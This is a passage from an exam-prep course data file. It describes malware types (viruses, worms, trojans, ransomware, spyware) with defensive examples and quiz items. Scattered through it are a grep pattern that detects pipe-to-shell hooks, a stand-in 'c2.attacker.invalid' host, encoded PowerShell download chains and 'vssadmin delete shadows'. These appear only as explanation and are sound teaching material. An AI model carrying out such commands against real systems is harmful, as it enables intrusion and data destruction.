        subtopic: "Malware & Human Threats",
        syllabusTags: ["Information & Cyber Security (10%)"],
        definition:
          "Malware (malicious software) is any program or script intentionally engineered to compromise confidentiality, integrity, or availability on a victim system—spanning viruses, worms, trojans, ransomware, spyware, rootkits, and fileless implants.",
        whyItExists:
          "Software vulnerabilities, macro-enabled documents, and deceptive downloads allow attackers to automate theft, extortion, cryptomining, and botnet recruitment at massive scale.",
        howItWorks:
          "1. **Delivery**: Phishing attachment, drive-by exploit, infected USB, or compromised package (`npm`/`PyPI` typosquatting).\n2. **Execution & Persistence**: Runs payload and survives reboots via Registry Run keys, `cron`, systemd units, or WMI subscriptions.\n3. **Command & Control (C2) & Evasion**: Contacts attacker C2 over HTTPS/DNS tunneling while using obfuscation, packing, or living-off-the-land binaries (`PowerShell`, `certutil`) to evade AV.\n4. **Actions on Objectives**: Encrypt files (ransomware), log keystrokes (spyware), or pivot laterally.",
        keyDetails: [
          "Fileless malware executes purely in RAM (e.g., PowerShell / reflective DLL injection) without dropping an `.exe` on disk, defeating naive file-hash antivirus.",
          "Rootkits hide processes, files, and network sockets at the kernel/bootkit level so OS tools (`ps`, `ls`) lie.",
          "Defense requires Endpoint Detection & Response (EDR) behavioral monitoring + application allowlisting + least privilege, not signature AV alone."
        ],
        workedExample: {
          title: "Fileless Living-off-the-Land (LotL) Malware Chain",
          scenario:
            "User opens a malicious invoice `.docm` macro. Instead of dropping `evil.exe`, the macro spawns `powershell -EncodedCommand ...` downloading a script straight into memory.",
          expectedOutcome:
            "Traditional disk-file AV sees no malicious `.exe` written to NTFS. Behavioral EDR detects `WINWORD.EXE -> powershell.exe` anomalous process tree and kills the PowerShell PID before C2 beaconing starts."
        },
        visual: {
          title: "Malware Execution & Behavioral EDR Detection Pipeline",
          caption: "Modern malware chains delivery, memory execution, persistence, and C2 beaconing.",
          spec: {
            kind: "architecture-flow",
            layout: "horizontal",
            boxes: [
              { id: "deliv", title: "1. Delivery", items: ["Phishing .docm", "Supply-chain pkg"], tone: "warn" },
              { id: "exec", title: "2. Execution", items: ["PowerShell in RAM", "(Fileless LotL)"], tone: "error" },
              { id: "pers", title: "3. Persistence", items: ["Registry Run / Cron", "Survives reboot"], tone: "error" },
              { id: "c2", title: "4. C2 & Impact", items: ["HTTPS beacon", "Data theft / Encrypt"], tone: "error" }
            ],
            links: [
              { from: "deliv", to: "exec", label: "Macro/Exploit" },
              { from: "exec", to: "pers", label: "Install Hook" },
              { from: "pers", to: "c2", label: "Exfiltrate" }
            ]
          },
          components: [
            { label: "Delivery Vector", desc: "Initial foothold via phishing, unpatched service, or poisoned dependency." },
            { label: "Fileless Execution", desc: "Runs scripts/shellcode in memory via legitimate OS binaries (LotL)." },
            { label: "Persistence & C2", desc: "Maintains reboot survival and fetches commands from attacker infrastructure." }
          ],
          walkthroughSteps: [
            "Malware arrives via an untrusted document macro or compromised update.",
            "It executes via an existing OS interpreter (`powershell.exe`/`bash`) in RAM to evade static disk scans.",
            "It establishes persistence (`Run` key or `systemd`) and opens an outbound C2 channel—where behavioral EDR catches the anomalous parent-child process chain."
          ]
        },
        examples: [
          {
            title: "Hunting Suspicious Persistence on Linux",
            description: "Checking common persistence locations (crontabs, systemd units, `~/.bashrc`) during triage.",
            language: "bash",
            code: "crontab -l\nls -la /etc/cron* /etc/systemd/system/*.service\ngrep -rn \"curl .*|.*sh\" ~/.bashrc /etc/profile",
            output: "Flags unexpected cron jobs or pipe-to-shell startup hooks"
          }
        ],
        comparisonTable: {
          title: "Core Malware Families at a Glance",
          headers: ["Type", "Needs Host File?", "Self-Replicates?", "Disguised / Primary Goal"],
          rows: [
            ["Virus", "Yes (attaches to host file/boot)", "Yes (on user execution)", "Corrupt/spread via infected files"],
            ["Worm", "No (standalone)", "Yes (autonomous over network)", "Rapid self-propagation, DoS/botnets"],
            ["Trojan", "No (standalone)", "No", "Masquerades as legitimate utility -> backdoor"],
            ["Ransomware", "No", "Sometimes (worm-like)", "Encrypts files + demands ransom"],
            ["Spyware", "No", "No", "Stealth keylogging, credential & screen theft"]
          ]
        },
        complexity: {
          notes: "Polymorphic/metamorphic engines mutate binary hashes per victim to defeat O(1) static SHA-256 blocklists."
        },
        prosCons: {
          advantages: [
            "Taxonomy lets SOC teams match containment playbooks quickly (e.g., network isolation for worms vs process kill for spyware)"
          ],
          disadvantages: [
            "Modern hybrids combine multiple behaviors (e.g., WannaCry = Ransomware + Worm; Emotet = Trojan + Loader)"
          ],
          useCases: [
            "Threat modeling, YARA rule authoring, and EDR behavioral telemetry tuning"
          ]
        },
        examPoints: [
          "**Fileless malware** resides in RAM using Living-off-the-Land binaries (PowerShell/WMI), leaving minimal disk artifacts.",
          "**Rootkits** operate at kernel/hypervisor/UEFI level to conceal malware processes and files from standard OS APIs.",
          "Polymorphic malware encrypts/packs its body differently on every infection to bypass static hash/signature AV."
        ],
        relatedConceptIds: ["sec-virus", "sec-worm", "sec-trojan", "sec-ransomware", "sec-spyware"],
        quickRevision: [
          {
            id: "qr-mal-1",
            type: "Conceptual",
            question: "How does 'fileless malware' evade traditional signature-based antivirus scanners?",
            answer: "It runs directly in system RAM using legitimate OS tools like PowerShell or WMI without writing a malicious executable to disk.",
            explanation: "Detecting it requires behavioral EDR monitoring of process trees and memory injection rather than static file hashing."
          },
          {
            id: "qr-mal-2",
            type: "Technical",
            question: "What makes a kernel-mode Rootkit especially difficult to detect from inside the infected OS?",
            answer: "It hooks OS system calls (`getdents`, `NtQuerySystemInformation`) so utilities like `ls` or Task Manager conceal its presence.",
            explanation: "Reliable remediation often requires offline disk inspection or clean OS re-imaging."
          }
        ]
      },
      {
        id: "sec-virus",
        title: "Computer Virus",
        difficulty: "Beginner",
        estimatedReadMins: 4,
        subtopic: "Malware & Human Threats",
        syllabusTags: ["Information & Cyber Security (10%)"],
        definition:
          "A computer virus is self-replicating malicious code that attaches itself to a legitimate host program, document macro, or boot sector and requires human action (launching the infected file) to execute and spread.",
        whyItExists:
          "Unlike standalone programs, binding malicious code into trusted binaries or Office documents piggybacks on normal user workflows (sharing files, booting USBs) to propagate silently.",
        howItWorks:
          "1. **Dormant / Attachment Phase**: Virus appends/prepends its stub to a host `.exe`, ELF binary, or `.docm` VBA macro.\n2. **Execution Phase (Human Trigger)**: User opens the infected document or runs the executable.\n3. **Replication Phase**: Virus searches writable directories or attached drives for clean host files and injects copies of itself.\n4. **Payload Phase**: Executes destructive or stealth logic (file corruption, wiper, backdoor).",
        keyDetails: [
          "Two defining exam traits of a Virus: (1) **Requires a host file/sector**, and (2) **Requires human execution/trigger** to spread.",
          "Macro viruses target Microsoft Office VBA (`AutoOpen()`); Boot-sector viruses overwrite the MBR/VBR before the OS loads.",
          "Polymorphic viruses vary their decryption stub per infection so static file signatures fail."
        ],
        workedExample: {
          title: "Office Macro Virus Spreading via Shared Network Drive",
          scenario:
            "An employee opens `Q4_Bonus.docm` and clicks 'Enable Content'. The `AutoOpen()` VBA macro runs.",
          expectedOutcome:
            "The macro infects `Normal.dotm` global template on that PC; every subsequent Word document created by that user automatically carries the viral macro onto shared team drives."
        },
        visual: {
          title: "Virus Infection Lifecycle (Host Attachment + User Trigger)",
          caption: "A virus cannot run alone—it hijacks a host file's execution flow when opened by a user.",
          spec: {
            kind: "state-steps",
            steps: [
              {
                stepTitle: "1. Clean Host File (report.docm / app.exe)",
                statusNote: "Normal entry point",
                cells: [
                  { label: "Header / Entry Point", highlight: "accent" },
                  { label: "Legitimate Code/Data", highlight: "success" }
                ]
              },
              {
                stepTitle: "2. Virus Attaches & Redirects Entry Point",
                statusNote: "Cannot execute independently",
                cells: [
                  { label: "Entry -> Viral Stub", highlight: "error" },
                  { label: "Original Code (still runs)", highlight: "dim" },
                  { label: "Virus Payload", highlight: "error" }
                ]
              },
              {
                stepTitle: "3. User Opens File -> Infects Other Host Files",
                statusNote: "Human trigger required per hop",
                cells: [
                  { label: "User Double-Clicks", highlight: "warn" },
                  { label: "Replicates to File B, C", highlight: "error" },
                  { label: "Runs Original App", highlight: "dim" }
                ]
              }
            ]
          },
          components: [
            { label: "Host File", desc: "Legitimate executable, macro document, or boot sector carrying the viral code." },
            { label: "Redirected Entry", desc: "Ensures viral code executes before returning control to the original program so the user notices nothing." },
            { label: "Human Trigger", desc: "Without a user opening/running the infected artifact, the virus stays dormant." }
          ],
          walkthroughSteps: [
            "The virus injects itself into an existing executable or document template and patches the entry point.",
            "While idle on disk, the virus does nothing until a user launches the infected file.",
            "On launch, the viral stub runs first, infects neighboring host files, and then resumes the original app to stay stealthy."
          ]
        },
        examples: [
          {
            title: "Disabling Untrusted Office Macros via Policy",
            description: "Blocking Mark-of-the-Web (MoTW) internet macros neutralizes the primary virus vector.",
            language: "text",
            code: "GPO: User Configuration -> Administrative Templates -> Microsoft Word -> Word Options -> Security -> Trust Center\nSetting: \"Block macros from running in Office files from the Internet\" = Enabled",
            output: "Downloaded .docm files open safely in Protected View without executing AutoOpen()"
          }
        ],
        complexity: {
          notes: "Spreads at human interaction speed—much slower than autonomous network worms."
        },
        prosCons: {
          advantages: [
            "Easy to understand distinction in security triage (infected host files vs standalone binaries)"
          ],
          disadvantages: [
            "File-infector viruses corrupt binaries, breaking code-signing signatures immediately"
          ],
          useCases: [
            "Defended via code signing (Authenticode), disabling Office macros, and EDR scanning"
          ]
        },
        examPoints: [
          "Virus vs Worm: A **Virus** attaches to a host file and needs **human action** to execute; a **Worm** is standalone and spreads **autonomously** over networks.",
          "Code signing detects file-infector viruses immediately because altering the binary invalidates the developer's digital signature.",
          "Blocking Internet-downloaded Office macros eliminates the most common enterprise macro-virus entry path."
        ],
        relatedConceptIds: ["sec-worm", "sec-trojan", "sec-malware"],
        quickRevision: [
          {
            id: "qr-virus-1",
            type: "Comparison",
            question: "What two characteristics distinguish a Computer Virus from a Worm?",
            answer: "A virus attaches to a host file/document and requires human execution to spread; a worm is standalone and self-propagates over networks without user interaction.",
            explanation: "Both self-replicate, but only worms travel autonomously across network vulnerabilities."
          },
          {
            id: "qr-virus-2",
            type: "Conceptual",
            question: "Why does OS binary code-signing effectively thwart classic file-infector viruses?",
            answer: "Appending viral bytes to a signed executable breaks its cryptographic signature, causing the OS loader to block execution.",
            explanation: "Modifying even 1 bit changes the binary's SHA-256 hash so signature verification fails."
          }
        ]
      },
      {
        id: "sec-worm",
        title: "Computer Worm",
        difficulty: "Beginner",
        estimatedReadMins: 5,
        subtopic: "Malware & Human Threats",
        syllabusTags: ["Information & Cyber Security (10%)"],
        definition:
          "A computer worm is a standalone, self-replicating malware program that actively scans networks and exploits unpatched vulnerabilities or weak credentials to propagate autonomously from host to host with zero human interaction.",
        whyItExists:
          "Because worms do not wait for a user to click a link or open a file, a single vulnerable service (like SMBv1 in WannaCry or RPC in Blaster) allows exponential global infection within minutes.",
        howItWorks:
          "1. **Target Discovery**: Infected host scans random IPs, local `/24` subnets, or Active Directory lists for open ports (e.g., TCP 445 SMB, TCP 22 SSH).\n2. **Autonomous Exploitation**: Sends exploit payload (buffer overflow, default SSH creds) directly to the listening daemon.\n3. **Self-Replication**: Transfers a copy of itself to the victim, launches the daemon, and immediately begins scanning the next subnet.\n4. **Side Effect**: Aggressive scanning alone saturates bandwidth and CPU, causing network-wide Denial of Service (e.g., SQL Slammer).",
        keyDetails: [
          "Standalone executable—needs NO host file and NO human double-click.",
          "Famous historical worms: Morris Worm (1988), SQL Slammer (2003, infected 75k hosts in 10 mins), Conficker (2008), WannaCry (2017 EternalBlue wormable ransomware).",
          "Stopped primarily by **timely patching**, **network segmentation (blocking East-West SMB 445)**, and **inline IPS**."
        ],
        workedExample: {
          title: "WannaCry Worm Propagating via EternalBlue (TCP 445)",
          scenario:
            "One laptop in a flat corporate LAN (`10.50.0.14`) contracts WannaCry. Two hundred unpatched Windows workstations on `10.50.0.0/24` expose SMBv1 on port 445.",
          expectedOutcome:
            "Without any user clicking anything, WannaCry sweeps `10.50.0.1..254:445`, exploits `MS17-010` directly in kernel space, installs itself across all 200 workstations within seconds, and locks their disks."
        },
        visual: {
          title: "Exponential Autonomous Worm Propagation Across Subnets",
          caption: "Zero user action required: each infected node scans and exploits unpatched neighbors on port 445.",
          spec: {
            kind: "graph",
            directed: true,
            viewBoxWidth: 540,
            viewBoxHeight: 230,
            nodes: [
              { id: "p0", x: 70, y: 115, label: "Host 0", sub: "Initial Exploit", highlight: "warn" },
              { id: "h1", x: 220, y: 55, label: "Host A", sub: "Port 445 Open", highlight: "warn" },
              { id: "h2", x: 220, y: 175, label: "Host B", sub: "Port 445 Open", highlight: "warn" },
              { id: "h3", x: 400, y: 40, label: "Host C", sub: "Infected t=2s", highlight: "warn" },
              { id: "h4", x: 400, y: 115, label: "Host D", sub: "Patched (Safe)", highlight: "success" },
              { id: "h5", x: 400, y: 190, label: "Host E", sub: "Infected t=2s", highlight: "warn" }
            ],
            edges: [
              { from: "p0", to: "h1", weight: "SMB Exploit", highlight: true },
              { from: "p0", to: "h2", weight: "SMB Exploit", highlight: true },
              { from: "h1", to: "h3", weight: "Auto-Scan", highlight: true },
              { from: "h1", to: "h4", weight: "Blocked", dashed: true },
              { from: "h2", to: "h5", weight: "Auto-Scan", highlight: true }
            ]
          },
          components: [
            { label: "Host 0", desc: "Patient zero begins scanning adjacent IPs immediately after compromise." },
            { label: "Unpatched Peers (A, B, C, E)", desc: "Exploited automatically over open port 445 without user clicks." },
            { label: "Patched / Segmented Host D", desc: "Resists propagation because MS17-010 is patched and port 445 is firewalled." }
          ],
          walkthroughSteps: [
            "Patient zero (Host 0) scans its subnet for open TCP port 445 and exploits unpatched Hosts A and B.",
            "Hosts A and B independently start scanning, infecting Hosts C and E exponentially within seconds.",
            "Host D survives because its SMB service is patched and isolated behind a host firewall."
          ]
        },
        examples: [
          {
            title: "Blocking East-West Worm Ports (SMBv1) via Host Firewall",
            description: "Disabling SMBv1 and restricting TCP 445 stops EternalBlue-style worms cold.",
            language: "bash",
            code: "# PowerShell: Disable legacy SMBv1 protocol\nDisable-WindowsOptionalFeature -Online -FeatureName SMB1Protocol -NoRestart",
            output: "SMBv1 disabled; lateral EternalBlue worm probes on port 445 fail"
          }
        ],
        complexity: {
          notes: "Infection count grows exponentially $O(k^t)$ until network saturation or unpatched target exhaustion."
        },
        prosCons: {
          advantages: [
            "Understanding worm mechanics highlights why patching critical RCEs and blocking East-West SMB/RDP matters"
          ],
          disadvantages: [
            "Fastest-spreading malware class; causes simultaneous outages and bandwidth exhaustion"
          ],
          useCases: [
            "Defended via automated patch management, micro-segmentation, and IPS signatures"
          ]
        },
        examPoints: [
          "A **Worm** spreads **autonomously across networks** with **NO human interaction** and **NO host file**.",
          "**WannaCry (2017)** combined ransomware encryption with an SMBv1 EternalBlue worm module—classic exam example.",
          "Network segmentation (blocking peer-to-peer workstation port 445/135) halts lateral worm cascades."
        ],
        relatedConceptIds: ["sec-virus", "sec-ransomware", "sec-ips", "sec-network-security"],
        quickRevision: [
          {
            id: "qr-worm-1",
            type: "Conceptual",
            question: "Why can a computer worm infect thousands of servers faster than a virus?",
            answer: "Because worms scan networks and exploit listening services autonomously without waiting for humans to share or open files.",
            explanation: "Zero human interaction turns propagation into an exponential network scan-and-exploit loop."
          },
          {
            id: "qr-worm-2",
            type: "Scenario",
            question: "Which single host-firewall rule best prevents workstations from spreading an EternalBlue-style worm to each other?",
            answer: "Blocking inbound peer-to-peer TCP port 445 (SMB) between workstations.",
            explanation: "Workstations rarely need to accept SMB connections from other workstations; restricting port 445 stops East-West worm movement."
          }
        ]
      },
      {
        id: "sec-trojan",
        title: "Trojan Horse",
        difficulty: "Beginner",
        estimatedReadMins: 4,
        subtopic: "Malware & Human Threats",
        syllabusTags: ["Information & Cyber Security (10%)"],
        definition:
          "A Trojan Horse is malicious software that masquerades as a legitimate, desirable application (such as a cracked game, PDF viewer, or pirated utility) to trick users into installing it, concealing hidden payloads like a Remote Access Trojan (RAT) or info-stealer.",
        whyItExists:
          "Named after the Greek myth: when perimeter firewalls block direct inbound exploits, attackers persuade authorized users to willingly download and run the payload themselves.",
        howItWorks:
          "1. **Lure / Disguise**: Packaged inside fake software installers, typosquatted `npm`/`PyPI` packages, or cracked software (`photoshop_crack.exe`).\n2. **Dual Execution**: On launch, it displays a plausible UI or installer (so the victim suspects nothing) while silently dropping a hidden payload.\n3. **Payload**: Opens a reverse TCP/HTTPS shell (RAT) outbound through the firewall to the attacker's C2 server, steals browser cookies/SSH keys, or installs crypto-miners.",
        keyDetails: [
          "Unlike viruses and worms, Trojans **DO NOT self-replicate**—they rely entirely on social deception per victim.",
          "RATs (Remote Access Trojans) initiate **outbound** C2 connections so stateful firewalls allow them cleanly!",
          "Under Discretionary Access Control (DAC), a Trojan inherits every permission of the logged-in user who ran it."
        ],
        workedExample: {
          title: "Reverse-Shell RAT Bypassing Stateful Outbound Firewall",
          scenario:
            "A developer downloads a fake `awesome-pdf-merger.exe` from a forum. The corporate firewall blocks all inbound connections.",
          expectedOutcome:
            "The Trojan launches a decoy PDF window while spawning an **outbound** HTTPS connection to `c2.attacker.invalid:443`. Because stateful firewalls permit outbound port 443, the attacker gains an interactive remote shell inside the LAN."
        },
        visual: {
          title: "Trojan Horse Execution & Outbound Reverse-Shell Bypass",
          caption: "Disguised app tricks the user into launching it; hidden RAT phones outbound past the firewall.",
          spec: {
            kind: "sequence",
            actors: ["Victim User", "Fake App (Trojan)", "Stateful Firewall", "Attacker C2"],
            messages: [
              { step: 1, from: 0, to: 1, label: "Run 'free-pdf-tool.exe'", tone: "warn" },
              { step: 2, from: 1, to: 0, label: "Show fake PDF UI (decoy)", tone: "neutral" },
              { step: 3, from: 1, to: 2, label: "Outbound HTTPS POST :443", note: "Allowed by outbound rule!", tone: "error" },
              { step: 4, from: 2, to: 3, label: "Forward beacon to Attacker C2", tone: "error" },
              { step: 5, from: 3, to: 1, label: "Return interactive shell commands", note: "Bypasses inbound block", tone: "error" }
            ]
          },
          components: [
            { label: "Decoy UI", desc: "Appears functional to keep the user from suspecting foul play." },
            { label: "Outbound HTTPS Beacon", desc: "Exploits permissive outbound port 443 rules to establish C2 control." },
            { label: "Non-Replicating", desc: "Spreads via trickery/downloads rather than self-copying across hosts." }
          ],
          walkthroughSteps: [
            "The victim willingly executes `free-pdf-tool.exe`, bypassing inbound perimeter defenses.",
            "The Trojan displays a normal-looking PDF tool while launching a hidden RAT thread in the background.",
            "The RAT initiates an outbound TLS connection on port 443 through the stateful firewall, letting the attacker send remote commands over the reply stream."
          ]
        },
        examples: [
          {
            title: "Detecting Suspicious Typosquatted Packages Before Install",
            description: "Checking package hashes/publishers prevents supply-chain Trojan installs.",
            language: "bash",
            code: "# Verify checksum & publisher signature before running downloaded binaries\nshasum -a 256 -c official_release.sha256",
            output: "installer.pkg: OK  (mismatch aborts trojanized binary)"
          }
        ],
        complexity: {
          notes: "Spreads linearly with social engineering lure success rather than exponential worm scanning."
        },
        prosCons: {
          advantages: [
            "Clearly highlights why non-admin daily user accounts and application allowlisting (AppLocker/Gatekeeper) matter"
          ],
          disadvantages: [
            "Outbound HTTPS RAT beacons blend with normal browser traffic unless TLS/EDR telemetry inspects process ancestry"
          ],
          useCases: [
            "Blocked via code-signing enforcement, software allowlisting, and standard-user least privilege"
          ]
        },
        examPoints: [
          "Trojans **do NOT self-replicate** (unlike Viruses and Worms); they disguise malicious payloads inside seemingly benign software.",
          "A **RAT (Remote Access Trojan)** gives attackers stealth interactive control via outbound C2 connections.",
          "Classic DAC weakness: Any Trojan executed by Alice inherits all of Alice's file read/write permissions."
        ],
        relatedConceptIds: ["sec-dac", "sec-virus", "sec-worm", "sec-spyware"],
        quickRevision: [
          {
            id: "qr-troj-1",
            type: "Comparison",
            question: "Do Trojan Horses self-replicate across files or networks like viruses and worms?",
            answer: "No.",
            explanation: "Trojans rely on deceiving users into downloading and running disguised programs rather than self-replicating."
          },
          {
            id: "qr-troj-2",
            type: "Scenario",
            question: "How does a Remote Access Trojan (RAT) let an attacker control an internal PC when the corporate firewall blocks ALL inbound ports?",
            answer: "The RAT initiates an outbound connection (e.g., HTTPS port 443) from inside the LAN to the attacker's C2 server.",
            explanation: "Stateful firewalls allow outbound web traffic and automatically permit return responses over that established socket."
          }
        ]
      },
      {
        id: "sec-ransomware",
        title: "Ransomware (Encryption & Double Extortion)",
        difficulty: "Intermediate",
        estimatedReadMins: 6,
        subtopic: "Malware & Human Threats",
        syllabusTags: ["Information & Cyber Security (10%)"],
        definition:
          "Ransomware is extortion malware that cryptographically locks victim files/systems using hybrid encryption (per-file symmetric AES/ChaCha20 keys wrapped by the attacker's asymmetric public key) and demands payment for the decryption key—often paired with data theft ('double extortion').",
        whyItExists:
          "Direct monetization via pseudonymous cryptocurrency turned cybercrime into 'Ransomware-as-a-Service' (RaaS), making availability + confidentiality extortion one of the highest-impact enterprise risks.",
        howItWorks:
          "1. **Initial Access & Escalation**: Enters via exposed RDP, phishing, or unpatched VPN, escalates to Domain Admin, and **deletes Volume Shadow Copies (`vssadmin`)** and online backups.\n2. **Data Exfiltration (Double Extortion)**: Quietly uploads sensitive files first so victims cannot ignore the ransom even with backups.\n3. **Hybrid Encryption**: Generates a unique random AES-256/ChaCha20 key per file, encrypts files rapidly, encrypts each file key with the attacker's **embedded RSA/ECC Public Key**, and drops `README_RESTORE.txt`. Only the attacker holds the matching Private Key.",
        keyDetails: [
          "Uses **Hybrid Cryptography**: fast AES/ChaCha20 encrypts terabytes quickly; attacker's embedded Public Key wraps the symmetric keys so victims cannot extract the decryption key from memory/binary!",
          "Targets **Availability** primarily (encryption) and **Confidentiality** via double-extortion leaks.",
          "Best defense: **3-2-1 Immutable / Offline (Air-Gapped) Backups**, MFA on VPN/RDP, EDR, and least-privilege admin separation."
        ],
        workedExample: {
          title: "Why Reversing the Binary Cannot Recover Victim Files",
          scenario:
            "A server is encrypted by LockBit-style ransomware. Analysts reverse-engineer the malware executable found on disk.",
          expectedOutcome:
            "The executable only contains the attacker's **RSA-2048 Public Key**. Each file was encrypted with a fresh random AES-256 key that was wrapped with that RSA Public Key and wiped from RAM—making offline decryption mathematically impossible without the attacker's off-host Private Key (unless backups exist)."
        },
        visual: {
          title: "Ransomware Hybrid Encryption & Double-Extortion Chain",
          caption: "Steals data, wipes shadow copies, and wraps per-file symmetric keys with the attacker's Public Key.",
          spec: {
            kind: "architecture-flow",
            layout: "horizontal",
            boxes: [
              { id: "prep", title: "1. Pre-Encrypt", items: ["Kill backups / VSS", "Exfiltrate PII (Double Extort)"], tone: "warn" },
              { id: "sym", title: "2. Fast File Lock", items: ["Gen random AES key K_i", "Encrypt *.docx, *.db"], tone: "error" },
              { id: "asym", title: "3. Wrap Key", items: ["E(Attacker_Pub, K_i)", "Wipe K_i from RAM"], tone: "error" },
              { id: "def", title: "4. Recovery Defense", items: ["Immutable Offline Backup", "Restore without paying"], tone: "success" }
            ],
            links: [
              { from: "prep", to: "sym", label: "Ready" },
              { from: "sym", to: "asym", label: "Wrap K_i" },
              { from: "asym", to: "def", label: "Countered by" }
            ]
          },
          components: [
            { label: "Shadow Copy Wipe", desc: "Destroys local OS snapshots (`vssadmin delete shadows`) before encryption starts." },
            { label: "Hybrid Locking", desc: "AES locks files fast; attacker's Public Key ensures only the attacker's Private Key can unlock `K_i`." },
            { label: "Immutable Backups", desc: "Write-protected/air-gapped backups survive admin compromise and restore availability." }
          ],
          walkthroughSteps: [
            "Before encrypting, ransomware exfiltrates sensitive databases (double extortion) and deletes local OS/NAS backups.",
            "It encrypts every file rapidly with a random symmetric key $K_i$, then encrypts $K_i$ using the attacker's embedded Public Key.",
            "Because the Private Key never touches the victim host, only tested immutable/offline backups guarantee recovery without paying."
          ]
        },
        examples: [
          {
            title: "Canary / Immutable Backup Verification Strategy",
            description: "Object-Lock WORM backups reject `DeleteObject` even from compromised root/admin keys.",
            language: "bash",
            code: "aws s3api put-object-lock-configuration --bucket corp-immutable-backups \\\n  --object-lock-configuration '{\"ObjectLockEnabled\":\"Enabled\",\"Rule\":{\"DefaultRetention\":{\"Mode\":\"COMPLIANCE\",\"Days\":30}}}'",
            output: "Attackers with stolen IAM admin keys receive AccessDenied on delete for 30 days"
          }
        ],
        complexity: {
          notes: "Hardware-accelerated AES lets modern ransomware encrypt ~100 GB/minute, outpacing slow manual detection."
        },
        prosCons: {
          advantages: [
            "Studying ransomware mechanics explains why immutable backups, MFA on RDP/VPN, and EDR containment are mandatory"
          ],
          disadvantages: [
            "Paying ransom funds criminals, offers no guarantee of intact decryption, and does not undo exfiltrated data leaks"
          ],
          useCases: [
            "Incident response tabletop drills and 3-2-1-1-0 backup architecture design"
          ]
        },
        examPoints: [
          "Ransomware violates **Availability** primarily (and **Confidentiality** under double extortion).",
          "Why can't analysts extract the decryption key from the ransomware binary? Because it encrypts with the attacker's **Public Key**; the Private Key stays on the attacker's server.",
          "The #1 recovery safeguard is **offline / air-gapped or WORM-immutable backups** (online synced folders get encrypted too!)."
        ],
        relatedConceptIds: ["sec-backup-dr", "sec-worm", "sec-asymmetric-encryption", "sec-cia-triad"],
        quickRevision: [
          {
            id: "qr-rans-1",
            type: "Conceptual",
            question: "Why do synced cloud drives (like standard OneDrive/Dropbox sync) fail as ransomware backups?",
            answer: "Because encrypted `.locked` files and deletions automatically sync to the cloud folder unless immutable version rollback is enforced.",
            explanation: "True backups must be offline, air-gapped, or protected by WORM Object Lock policies that compromised endpoints cannot delete."
          },
          {
            id: "qr-rans-2",
            type: "Technical",
            question: "What is 'Double Extortion' in modern ransomware attacks?",
            answer: "Stealing sensitive data before encrypting disks, then threatening to leak the stolen data publicly even if the victim restores from backups.",
            explanation: "This turns an Availability incident into both an Availability and Confidentiality/regulatory breach."
          }
        ]
      },
      {
        id: "sec-spyware",
        title: "Spyware & Keyloggers",
        difficulty: "Beginner",
        estimatedReadMins: 4,
        subtopic: "Malware & Human Threats",
        syllabusTags: ["Information & Cyber Security (10%)"],
        definition:
          "Spyware is covert surveillance malware that silently monitors user activity—capturing keystrokes (keyloggers), screenshots, microphone/webcam feeds, browser session cookies, and saved credentials—and exfiltrates them to an attacker.",
        whyItExists:
          "Even when HTTPS/TLS encrypts all network packets on the wire, spyware captures passwords, credit cards, and corporate secrets directly inside the endpoint before encryption ever happens.",
        howItWorks:
          "1. **Installation**: Bundled with adware/Trojans, malicious browser extensions, or hardware USB keyloggers.\n2. **Hooking / Data Harvest**: Software keyloggers register OS keyboard hooks (`SetWindowsHookEx`), read `/dev/input/event*`, or scrape Chrome's local `Login Data` SQLite & session cookies.\n3. **Stealth Exfiltration**: Buffers captured logs locally and transmits compressed summaries periodically over HTTPS/DNS to evade spike detection.",
        keyDetails: [
          "Spyware violates **Confidentiality** silently—victims often notice zero performance degradation.",
          "Keyloggers bypass HTTPS/TLS completely because they read keystrokes at the OS/browser input layer before encryption.",
          "Hardware keyloggers sit physically between a USB keyboard and PC port, leaving zero OS software footprint."
        ],
        workedExample: {
          title: "Info-Stealer Bypassing HTTPS via Browser Cookie & Hook Theft",
          scenario:
            "Alice logs into her cloud console over TLS 1.3 while an info-stealer spyware extension runs in her browser.",
          expectedOutcome:
            "TLS protects the password on the wire, but the spyware reads `input[type=password]` directly from the DOM and steals the resulting authenticated session cookie—letting the attacker replay Alice's session remotely."
        },
        visual: {
          title: "Why Spyware Bypasses Wire Encryption (HTTPS)",
          caption: "Spyware captures plaintext at the endpoint keyboard/browser layer before TLS encrypts it.",
          spec: {
            kind: "architecture-flow",
            layout: "horizontal",
            boxes: [
              { id: "kbd", title: "Keyboard / DOM", items: ["User types secret pw", "Plaintext in OS/RAM"], tone: "accent" },
              { id: "spy", title: "Spyware Hook", subtitle: "Pre-TLS Capture", items: ["Logs keystrokes + cookies", "Exfiltrates quietly"], tone: "error" },
              { id: "tls", title: "TLS 1.3 Tunnel", items: ["Encrypts wire packets", "Cannot stop endpoint hook"], tone: "success" }
            ],
            links: [
              { from: "kbd", to: "spy", label: "Hooked Plaintext" },
              { from: "kbd", to: "tls", label: "Normal App Flow" }
            ]
          },
          components: [
            { label: "Endpoint Input Layer", desc: "Where passwords and session cookies exist in plaintext before encryption." },
            { label: "Spyware Hook", desc: "Captures keystrokes, clipboard, or browser profiles silently." },
            { label: "TLS Tunnel", desc: "Protects traffic in transit, not against a compromised endpoint." }
          ],
          walkthroughSteps: [
            "User types credentials into the keyboard or browser form.",
            "Spyware intercepts the keystroke event or browser cookie store right inside the endpoint.",
            "Even though TLS encrypts the packet on the network, the attacker already captured the plaintext secret pre-encryption."
          ]
        },
        examples: [
          {
            title: "Mitigating Endpoint Spyware Exposure",
            description: "Hardware MFA (FIDO2) and restricting browser extension permissions limit credential theft.",
            language: "text",
            code: "1. Enforce FIDO2/WebAuthn MFA (stolen password alone cannot log in)\n2. Chrome Enterprise ExtensionInstallBlocklist = [\"*\"] + explicit allowlist\n3. Hardware-backed OS token binding (DBSC / TPM-bound cookies)",
            output: "Stolen password or unbound cookie is useless on attacker's remote machine"
          }
        ],
        complexity: {
          notes: "Negligible CPU/network footprint (<1% overhead) specifically to remain undetected."
        },
        prosCons: {
          advantages: [
            "Highlights the boundary between transport security (TLS) and endpoint integrity (EDR + least privilege)"
          ],
          disadvantages: [
            "Silent persistence can leak months of secrets and cookies before detection"
          ],
          useCases: [
            "Defended via EDR hook monitoring, FIDO2 MFA, extension allowlists, and physical USB locks"
          ]
        },
        examPoints: [
          "Spyware & Keyloggers primarily violate **Confidentiality**.",
          "HTTPS/TLS does NOT protect against keyloggers or info-stealers because capture occurs at the endpoint *before* encryption.",
          "Hardware keyloggers leave zero software artifacts on disk; physical port inspection and FIDO2 MFA counter them."
        ],
        relatedConceptIds: ["sec-trojan", "sec-session-hijacking", "sec-mfa"],
        quickRevision: [
          {
